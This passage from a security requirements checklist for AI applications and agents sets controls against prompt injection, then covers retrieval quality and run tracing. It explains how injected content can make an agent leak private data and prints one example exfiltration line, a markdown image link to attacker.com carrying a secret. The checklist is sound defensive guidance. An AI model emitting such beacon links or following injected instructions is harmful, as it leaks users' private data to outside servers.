- **N/A when:** `UNTRUSTED` flag is off or system has zero write/external-action tools.
- **See also:** Connects to `AIA-TLS.09` and `AUT-AIS.02` (`types/automation-and-business-systems.md`).
- **Basis:** `categories/01-development-and-engineering/02-service-specialties/ai-applications-and-agents.md` (Sec 2–4); `research/rn-01-owasp-llm-top-10.md`. Confidence: `REPO`.

### AIA-INJ.03 - The system is checked for the dangerous combination of private data access, untrusted input, and external communication, and one of the three is removed or controlled
- **Tag:** C:UNTRUSTED — Breaks the "lethal trifecta" that enables silent data exfiltration via prompt injection.
- **Why required:** Any agent that simultaneously (1) reads private data, (2) processes untrusted external content, and (3) can communicate externally (email, HTTP fetch, markdown image links) can be tricked into exfiltrating private data.
- **Satisfied when:** A brief architecture security note explicitly maps the three legs (private data access, untrusted input, external egress) and documents which leg is removed or strictly gated (e.g., no arbitrary outbound egress + human approval on external sends + strict output allow-list).
- **Evidence:** Signed client/stakeholder approval or written sign-off record in project tracker.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM01: Prompt Injection`, `LLM02: Sensitive Information Disclosure`) (`https://owasp.org/www-project-top-10-for-large-language-model-applications/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Which of the three legs is removed or gated for the product's use case (Development with Legal/client).
- **N/A when:** `UNTRUSTED` flag is off.
- **See also:** Connects to `AIA-INJ.04` and `AIA-TLS.04`.
- **Basis:** `GAP: repo is silent` on the explicit three-leg exfiltration check; verified at OWASP LLM Top 10 (`LLM01`/`LLM02`). Confidence: `EXTERNAL`.

### AIA-INJ.04 - Ways to send data out limited (outbound destination allow-lists, no automatically loaded links or images built from model output)
- **Tag:** C:UNTRUSTED — Blocks silent exfiltration via markdown image beacons (`![img](https://attacker.com/?q=secret)`) or arbitrary webhook/email calls.
- **Why required:** Even without write tools, rendering unvalidated model-generated external image URLs or link previews in a web/chat UI automatically sends browser HTTP requests containing leaked context to attacker servers.
- **Satisfied when:** UI markdown/HTML renderer strips or blocks external images/auto-fetched links from model output (or restricts to allow-listed first-party domains), and outbound tool/API calls enforce `AIA-TLS.04` destination allow-lists.
- **Evidence:** HTTP response/header capture or validator output from staging/production.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM05: Improper Output Handling`) (`https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Allowed media/link domains in chat UI rendering (Development).
- **N/A when:** `UNTRUSTED` flag is off.
- **See also:** Connects to `AIA-TLS.04` and `AIA-INJ.08`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/security-and-privacy-engineering.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM05`). Confidence: `REPO`.

### AIA-INJ.05 - Damage from a successful attack limited by least-privilege tools and per-user access
- **Tag:** C:UNTRUSTED — Provides defense-in-depth containment when a novel prompt injection bypasses prompt-level defenses.
- **Why required:** Prompt-level defenses are probabilistic and can be bypassed; deterministic authorization and least-privilege tool scoping ensure a successful injection cannot access other users' or tenants' data.
- **Satisfied when:** Tool execution and RAG retrieval enforce per-user/per-tenant authorization (`AIA-RAG.05`, `AIA-TLS.01`, `AIA-TLS.15`) independently of the LLM's reasoning, verified by cross-user/cross-tenant negative tests.
- **Evidence:** Automated test suite output or CI pipeline run link attached to PR/release.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM01`, `LLM06`) (`https://owasp.org/www-project-top-10-for-large-language-model-applications/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** none
- **N/A when:** `UNTRUSTED` flag is off.
- **See also:** Connects to `AIA-TLS.01`, `AIA-TLS.15`, and `AIA-RAG.05`.
- **Basis:** `categories/01-development-and-engineering/02-service-specialties/ai-applications-and-agents.md` (Sec 2); `security-and-privacy-engineering.md` (Sec 2). Confidence: `REPO`.

### AIA-INJ.06 - Direct and indirect injection attempts included in the evaluation set and in the pre-launch attack test
- **Tag:** C:UNTRUSTED — Verifies prompt-injection controls empirically against concrete attack payloads before go-live.
- **Why required:** Controls that are only designed on paper often fail against real indirect payloads hidden in PDFs, emails, or HTML comments.
- **Satisfied when:** The evaluation dataset (`AIA-EVL.01`) and pre-launch attack test (`AIA-TST.03`) include both direct user-prompt overrides and indirect injection payloads inside retrieved/uploaded content, with pass results recorded.
- **Evidence:** Automated test suite output or CI pipeline run link attached to PR/release.
- **Reference values:** `04-engineering-standards/llmops-and-model-governance.md` (Sec 2, "Evaluation & Release Gates").
- **Decide per project:** Specific adversarial test cases matching the app's untrusted channels (Development).
- **N/A when:** `UNTRUSTED` flag is off.
- **See also:** Connects to `AIA-EVL.01` and `AIA-TST.03`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `ai-applications-and-agents.md` (Sec 5). Confidence: `REPO`.

### AIA-INJ.07 - Output checked for secrets and personal data before it reaches a user or another system
- **Tag:** C:UNTRUSTED — Prevents sensitive system tokens, internal credentials, or other users' PII from leaking in model responses (`OWASP LLM02`).
- **Why required:** If a prompt injection or RAG retrieval bug pulls secrets or sensitive PII into context, an output filter acts as a last line of defense before text is returned.
- **Satisfied when:** An output-filtering check scans model responses for secret patterns (API key prefixes, bearer tokens) and configured sensitive PII patterns before returning to the client or downstream system, verified by unit tests.
- **Evidence:** Signed client/stakeholder approval or written sign-off record in project tracker.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM02: Sensitive Information Disclosure`) (`https://genai.owasp.org/llmrisk/llm022025-sensitive-information-disclosure/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Sensitive data patterns to redact or block on output (Development with Legal).
- **N/A when:** `UNTRUSTED` flag is off and system has zero access to secrets or PII.
- **See also:** Connects to `AIA-PRV.02` and `AIA-TLS.03`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/security-and-privacy-engineering.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM02`). Confidence: `REPO`.

### AIA-INJ.08 - Model output never trusted for security decisions, and escaped before display so it cannot inject scripts into pages
- **Tag:** M — Prevents XSS and authorization bypasses caused by treating LLM text as trusted HTML or security truth (`OWASP LLM05`).
- **Why required:** Models can emit `<script>` tags, unsafe HTML, or spoofed JSON/authorization claims; rendering raw model output in a browser or trusting it for access control creates direct XSS and privilege-escalation vulnerabilities.
- **Satisfied when:** UI rendering escapes/sanitizes all model-generated markdown/HTML (blocking inline scripts and `javascript:` URLs), and zero authorization or routing security checks rely on unvalidated model output.
- **Evidence:** Automated test suite output or CI pipeline run link attached to PR/release.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM05: Improper Output Handling`) (`https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** none
- **N/A when:** Never N/A for AI applications or agents.
- **See also:** Tightens `MOD-AI.05` and `CORE-SEC.04` (XSS prevention).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/security-and-privacy-engineering.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM05`). Confidence: `REPO`.

### AIA-INJ.09 - Automatic detection or filtering of injection patterns, as an extra layer and never the only defence
- **Tag:** O — Adds a lightweight heuristic or classifier signal to flag obvious injection attempts for logging/alerting.
- **Why worth doing:** Helps detect active probing and abuse patterns in production logs.
- **Do it when:** Public-facing or high-volume AI endpoints need automated abuse telemetry.
- **Satisfied when:** An input classifier or pattern detector flags suspected injection attempts to security logs/alerts without replacing deterministic controls (`AIA-INJ.02`–`05`).
- **Evidence:** Automated test suite output or CI pipeline run link attached to PR/release.
- **See also:** `AIA-OBS.03` (abuse/error alerts).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2). Confidence: `REPO`.

---

## Section 7: Retrieval and knowledge (`AIA-RAG`)

### AIA-RAG.02 - Document chunking strategy, chunk size/overlap, and metadata schema documented and tested on real questions
- **Tag:** C:RAG — Prevents context fragmentation and ensures filters (tenant, date, source, permissions) work at retrieval time.
- **Why required:** Arbitrary fixed-character splitting cuts tables, headings, and clauses mid-thought, degrading retrieval accuracy, while missing metadata prevents permission filtering and source attribution.
- **Satisfied when:** The ingestion pipeline config specifies chunking method, token/character size, overlap, and required metadata fields (including tenant/ACL identifiers where applicable), and sample-document ingestion tests verify non-empty chunks with populated metadata on real queries.
- **Evidence:** Automated test suite output or CI pipeline run link attached to PR/release.
- **Reference values:** `04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2, "Ingestion & Chunking").
- **Decide per project:** Chunking unit (structural/markdown-aware vs. fixed token window), chunk size, and metadata fields per document corpus (Development).
- **N/A when:** `RAG` flag is off.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2). Confidence: `REPO`.

### AIA-RAG.03 - Embedding model name and version pinned alongside a documented re-indexing procedure for model upgrades
- **Tag:** C:RAG — Prevents silent vector-space mismatches when an embedding model changes between ingestion and query time.
- **Why required:** Querying a vector index built with one embedding model using vectors from a different model or version produces meaningless similarity scores and silent retrieval failure (`OWASP LLM08: Vector and Embedding Weaknesses`).
- **Satisfied when:** The exact embedding model identifier and dimension count are pinned in configuration, ingestion/query paths read the same pinned constant, and a runbook section documents the blue/green or batch re-indexing steps required to change embedding models.
- **Evidence:** Versioned Markdown document, ADR, or PR-reviewed specification in the repository.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM08: Vector and Embedding Weaknesses`) (`https://genai.owasp.org/llmrisk/llm082025-vector-and-embedding-weaknesses/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Embedding model choice and whether zero-downtime dual-index cutover is needed during upgrades (Development).
- **N/A when:** `RAG` flag is off.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM08`). Confidence: `REPO`.

### AIA-RAG.04 - Retrieval quality evaluated (context relevance, faithfulness, and answer relevance) on representative queries with known right sources
- **Tag:** C:RAG — Separates retrieval failures from generation failures before release.
- **Why required:** When a RAG system gives wrong answers, teams cannot fix it reliably without measuring whether the retriever failed to fetch the right chunks (context relevance) or the generator ignored/contradicted the chunks (faithfulness).
- **Satisfied when:** A benchmark set of representative client queries (with expected source docs/answers) is run before release, recording scores/pass rates for retrieval relevance, groundedness/faithfulness, and answer relevance in the release evaluation report.
- **Evidence:** Signed client/stakeholder approval or written sign-off record in project tracker.
- **Reference values:** `04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2, "RAG Evaluation / RAG Triad").
- **Decide per project:** Minimum acceptable pass thresholds and evaluation dataset size per project risk tier (Development with client).
- **N/A when:** `RAG` flag is off.
- **See also:** Connects to `AIA-EVL.08`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2). Confidence: `REPO`.

### AIA-RAG.07 - Source citations or document provenance returned in responses and verifiable against retrieved chunks; answers without support say so
- **Tag:** C:RAG — Allows users to verify AI claims against primary source documents and spot hallucinations quickly.
- **Why required:** Uncited RAG answers force users to blindly trust generated text, making factual errors and out-of-date source claims invisible.
- **Satisfied when:** Responses include source identifiers (document title, URL/ID, or chunk reference) mapped to the actual retrieved chunks for that turn, unsupported queries return an explicit "not found / insufficient support" response, and tests confirm cited IDs exist in retrieved context rather than being fabricated.
- **Evidence:** Automated test suite output or CI pipeline run link attached to PR/release.
- **Reference values:** `04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2); NIST AI RMF (`MEASURE` / `MAP` transparency) (`research/rn-01-nist-ai-rmf-governance.md`).
- **Decide per project:** Citation UI format (inline links, footnote list, or expandable chunk drawer) (Development with client).
- **N/A when:** `RAG` flag is off.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2). Confidence: `REPO`.

### AIA-RAG.11 - Hybrid search (lexical + semantic) or reranking evaluated where pure vector search misses exact identifiers
- **Tag:** O — Improves recall on SKUs, error codes, proper nouns, and exact policy numbers where dense embeddings underperform.
- **Why worth doing:** Pure semantic vector search frequently ranks conceptually similar paragraphs above exact matches for product codes, acronyms, or clause numbers.
- **Satisfied when:** Exact-match queries (SKUs, IDs, names) are tested during retrieval evaluation; if pure vector recall misses them, lexical/BM25 hybrid search or a reranker is enabled and re-tested.
- **Evidence:** Automated test suite output or CI pipeline run link attached to PR/release.
- **N/A when:** Corpus contains only narrative prose with no exact-identifier lookup queries.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2). Confidence: `REPO`.

### AIA-RAG.13 - Vector database and indexing architecture selected and documented (see `ENG-Q16`; candidate examples: pgvector, Qdrant, Pinecone — not a decision)
- **Tag:** C:RAG — Ensures vector storage choice aligns with tenant isolation, scale, and operational ownership constraints.
- **Why required:** Choosing a vector store without checking metadata-filtering support, tenant isolation (`MOD-AI.10` / `AIA-RAG.06`), backup/restore behavior (`AIA-RAG.10`), or client hosting constraints forces painful migrations later.
- **Satisfied when:** The selected vector store and index configuration (distance metric, metadata filter fields, hosting/backup model) are documented in the architecture decision record, explicitly noting alignment with `MOD-AI.10` tenant isolation and `ENG-Q16`.
- **Evidence:** Backup configuration screenshot/file and dated restore-drill verification log.
- **Reference values:** `open-questions.md` (`ENG-Q16`); `04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2).
- **Decide per project:** Vector database engine and managed vs. self-hosted deployment per client infrastructure and scale (Development with client).
- **N/A when:** `RAG` flag is off (no vector embeddings stored or queried).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2); `categories/01-development-and-engineering/open-questions.md` (`ENG-Q16`). Confidence: `REPO`.

---

## Section 12: Observability and operations (`AIA-OBS`)

### AIA-OBS.01 - Each run traced (prompt versions, inputs, retrieved context IDs, tool calls, outputs, token counts, tool-call latency, total time, and cost) with privacy controls on what is kept
- **Tag:** M — Accelerates root-cause debugging of slow, expensive, or inaccurate multi-step AI runs while keeping PII/secrets bounded.
- **Why required:** Standard HTTP logs only show one outer API request, hiding which retrieval step, prompt template, or tool call caused a failure, quality regression, or cost spike.
- **Satisfied when:** End-to-end traces record per-step spans with prompt template version, model ID, input/output token counts, retrieved chunk IDs, tool-call duration, and run cost in the project's observability backend, with PII/secrets redacted per `AIA-PRV.03`.
- **Evidence:** Automated security/dependency scan report or dated audit summary in PR/CI.
- **Reference values:** `04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `observability-and-operational-readiness.md` (Sec 2).
- **Decide per project:** Observability/tracing tool, sampling rate, and trace retention window (Development with Legal).
- **N/A when:** Never N/A for production AI applications or agents.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `observability-and-telemetry.md`. Confidence: `REPO`.
